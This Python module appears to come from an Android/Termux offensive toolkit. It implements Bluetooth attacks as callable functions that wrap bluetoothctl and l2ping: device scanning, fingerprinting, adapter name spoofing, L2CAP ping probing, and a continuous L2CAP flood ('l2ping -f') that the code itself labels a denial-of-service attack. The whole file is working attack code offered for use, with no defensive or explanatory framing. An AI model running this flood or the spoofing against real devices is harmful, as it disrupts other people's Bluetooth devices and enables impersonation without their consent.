"""Bluetooth attacks: discovery, fingerprinting, name spoofing, probing,
L2CAP flooding.

Requires the bluez package (bluetoothctl / hcitool / l2ping). On Android the
local adapter usually works without root; some actions (name changes) depend
on the Android BT stack and are reported honestly.
"""

import shutil

from .. import runner
from . import recon


def _require(app, tool: str) -> bool:
    if not shutil.which(tool):
        app.session.event(
            f"bluetooth: {tool} not installed - bluez was removed from the "
            "official Termux repos; try 'bash install.sh --full' "
            "(experimental source build)", "WARN")
        return False
    return True


def scan(app, seconds=None):
    """Discover nearby devices (delegates to recon.bluetooth_scan)."""
    return recon.bluetooth_scan(app, seconds)


def device_info(app, mac: str):
    session = app.session
    session.section(f"BLUETOOTH: FINGERPRINT {mac}")
    if not _require(app, "bluetoothctl"):
        return None
    res = runner.run(["bluetoothctl", "info", mac], timeout=15)
    out = res.text().strip()
    for line in out.splitlines():
        session.tool_line(line)
    session.kv(f"bt_info_{mac}", out[-2000:])
    session.finding("bluetooth", f"fingerprint collected for {mac}")
    print(out)
    return out


def spoof_name(app, new_name: str):
    """Try to rename the local adapter (best effort on Android)."""
    session = app.session
    session.section("BLUETOOTH: NAME SPOOF")
    if not _require(app, "bluetoothctl"):
        return False
    ok = False
    for cmd in (["bluetoothctl", "system-alias", new_name],
                ["bluetoothctl", "system-name", new_name]):
        res = runner.run(cmd, timeout=10)
        if res.ok:
            ok = True
            session.event(f"bluetooth: adapter alias set to '{new_name}'", "OK")
            break
        session.tool_line(res.text().strip())
    if not ok:
        session.event("bluetooth: could not change adapter name on this stack "
                      "(may require root / different bluez build)", "WARN")
    session.finding("bluetooth",
                    f"name spoof {'applied' if ok else 'attempted'}: '{new_name}'")
    return ok


def probe(app, mac: str, count: int = 5):
    """L2CAP probe: is the device reachable / vulnerable to ping floods?"""
    session = app.session
    session.section(f"BLUETOOTH: PROBE {mac}")
    if not _require(app, "l2ping"):
        return None
    res = runner.run(["l2ping", "-c", str(count), mac], timeout=count * 3 + 10)
    out = res.text().strip()
    for line in out.splitlines()[-15:]:
        session.tool_line(line)
    reachable = "bytes from" in out or "42.5" in out or res.code == 0
    session.finding("bluetooth",
                    f"probe {mac}: {'reachable' if reachable else 'no reply'}")
    print(out)
    return out


def flood(app, mac: str):
    """L2CAP flood (l2ping -f) until cancelled - DoS / wake-up attack."""
    session = app.session
    session.section(f"BLUETOOTH: FLOOD {mac}")
    if not _require(app, "l2ping"):
        session.finding("bluetooth", f"FAILED: l2ping missing (cannot flood {mac})")
        return False
    session.event(f"bluetooth: flooding {mac} ... (Ctrl+C to stop)")
    code, cancelled, _ = runner.run_stream(
        ["l2ping", "-f", mac],
        on_line=lambda ln: session.tool_line(ln),
    )
    session.finding("bluetooth",
                    f"flood {mac} {'stopped by user' if cancelled else 'finished'}")
    return True
